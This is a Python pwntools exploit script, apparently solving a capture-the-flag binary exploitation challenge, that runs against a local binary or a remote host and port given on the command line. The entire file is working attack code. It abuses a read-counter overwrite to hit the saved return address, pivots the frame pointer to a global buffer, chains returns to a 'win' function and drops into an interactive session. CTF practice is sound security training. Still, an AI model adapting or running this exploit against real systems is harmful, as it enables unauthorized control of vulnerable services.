from pwn import *
import sys

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote


def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process("./challenge")


chall = conn()


def p(val):
    return p64(val, endian='little')


# There is no prompt to wait for, and a short read still moves the counter by 8.
# The sleeps make sure that every send is consumed by its own read.
chall.recv(timeout=10)

_win = 0x401160
_user = 0x404000
_vuln = 0x4011f0

# pass 1: read 14 sets i = 0x70, so the last read hits the return address
for i in range(6):
    sleep(0.5)
    chall.sendline(p(0x7000000070))
for i in range(2):
    chall.send(p(0x7000000070))
chall.sendline(p(_vuln + 4))
sleep(1)

# pass 2: rbp = user + 0x70, return to vuln + 4, then win
for i in range(9):
    sleep(1)
    chall.sendline(b'123')

sleep(1)
chall.send(p(_user + 0x70))
sleep(1)
chall.send(p(_vuln + 4))
sleep(1)
chall.send(p(_win))
sleep(1)
chall.send(p(0x6400401160))     # low half: win, high half: i = 100
sleep(1)
chall.send(p(0))                # clears i again, the slot is now a clean win address
sleep(1)

# pass 3: the buffer is now the global "user"
chall.sendline(b'admin\x00')
for i in range(14):
    sleep(1)
    chall.sendline()

chall.interactive()
